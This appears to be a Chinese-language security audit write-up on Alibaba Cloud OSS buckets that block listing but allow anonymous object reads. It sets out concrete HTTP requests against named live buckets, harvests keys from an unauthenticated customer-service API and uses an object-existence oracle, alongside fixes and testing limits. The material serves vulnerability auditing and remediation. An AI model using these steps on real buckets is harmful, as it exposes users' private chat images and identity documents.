# 阿里云 OSS「禁列不禁读」判定与利用

## 三态判据（先做这个，30 秒定性）
| 请求 | 响应 | 含义 |
|---|---|---|
| `GET /?list-type=2` | `403 AccessDenied` + `The bucket you access does not belong to you` | 桶存在且列桶私有（**不是终点**） |
| `GET /<prefix>/zzz-<rand>.png` | `404 NoSuchKey` | 对象级匿名 GetObject **放行** |
| 同上 | `403 AccessDenied` | 对象级也私有，收手 |
| 同上 | `200` | 撞到真实 key |

## 实测样例（本桶）
```
# 桶级：403
GET https://<BUCKET>.oss-accelerate.aliyuncs.com/?list-type=2&max-keys=1000&prefix=chat/
→ 403 <Code>AccessDenied</Code> <Message>The bucket you access does not belong to you.</Message>

# 对象级：200（无 Cookie / 无 Authorization / 无 AK）
HEAD /chat/20261119/20261119-1179386262524919808.png
→ 200 Content-Type: image/png, Content-Length: 70, x-oss-object-type: Normal

# 存在性 oracle
GET /chat/20261119/zzz-not-exist-abc123.png → 404 <Code>NoSuchKey</Code> (402B)

# 真实内容（Range 只取文件头，省流量）
GET /chat/20261117/20261117-1178684705101709312.png  Range: bytes=0-63
→ 206，0-63 = 89504E47 0000... IHDR 512x512；完整对象 35515B
```

抽样 16/16 全 200，大小 67B–35515B，目录跨 2024-02 → 2026-11，含 512×512 用户截图与 225×225 照片。

## key 从哪来（本类漏洞的关键闭环）
本例客服网关零鉴权，直接吐出图片 URL：
```
GET https://<客服域>/client/chatMessage/tourists/getPage?pageNum=1&pageSize=50&userId=1
→ totalElements=434，其中 386 条 image 消息均指向该 OSS 桶
```
路径规律：`chat/{yyyyMMdd}/{yyyyMMdd}-{snowflake}.{png|jpg}`（snowflake 不可凭据强度验证，必须从接口/页面/日志拿 key）。

## 同族实例：第二只桶（cchatpkmy，oss-accelerate，cn-hongkong）
2026-11-19 同一运营方第二只桶复验（finding_id=765），形状完全一致：

```
# 桶级列举：403
GET https://cchatpkmy.oss-accelerate.aliyuncs.com/?list-type=2&max-keys=10
→ 403 <Code>AccessDenied</Code> <Message>The bucket you access does not belong to you.</Message> <EC>0003-00000905</EC>

# 对象级匿名读：206
GET https://cchatpkmy.oss-accelerate.aliyuncs.com/chat/20261112/20261112-1176977471187582976.jpg
Range: bytes=0-63
→ 206 Partial Content, image/jpeg, Content-Length: 16983, Content-Range: bytes 0-63/16983
  文件头 FFD8FFE0（JPEG）

# 存在性 oracle：404
GET https://cchatpkmy.oss-accelerate.aliyuncs.com/chat/<不存在key> → 404 <Code>NoSuchKey</Code>

# key 来源：零鉴权客服拿单接口
GET https://<客服域>/client/chatMessage/tourists/getAgents?appName=<brand>
→ 200 {"code":0,"msg":"成功","data":[{"name":"...","id":"...",
   "headImg":"https://cchatpkmy.oss-accelerate.aliyuncs.com/chat/20261112/....jpg"}]}
```

**审计要点**：同一运营方常有多只同构桶（不同 appName / 客服域 / 租户）。发现一只后，把已知客服接口里所有 `oss-accelerate` 直链的 host 收集去重，逐只复核「403 列举 + 404 随机 key + 200/206 真实 key」，不要只报一只。

## 影响
- 匿名可下载用户上传的聊天图片 → 可能是身份证/银行卡/转账凭证截图（PII + 潜在凭证泄露）；
- 404/200 差异构成对象存在性 oracle，可验证猜测的 key；
- 若桶内还有备份/配置对象，一颗 key 就能扩展到敏感文件。

## 常见漏报原因
1. 只打了 `?list-type=2` 见 403 就判"私有桶安全" ← 本类最高频错误；
2. 未带 `--noproxy '*'`，代理页返回 403/200 造成全部误判；
3. 只试 `oss-<region>.aliyuncs.com`，漏了 `oss-accelerate.aliyuncs.com`（或反之）；
4. 没有 key 就放弃 —— 先去零鉴权客服/订单/工单接口把 key 捞出来；
5. 只验一只桶就收工 —— 同运营方通常成组出现。

## 修复方向
- 对象 ACL 统一 private，出图走带时效的预签名 URL；
- 桶策略显式 deny `anonymous` 的 `oss:GetObject`；
- 客服接口加鉴权与 userId 归属校验（本例 key 泄露源头）。

## 边界
只做 HEAD + Range 抽样；不遍历、不整桶下载；PII 内容只记尺寸/哈希，不落原图。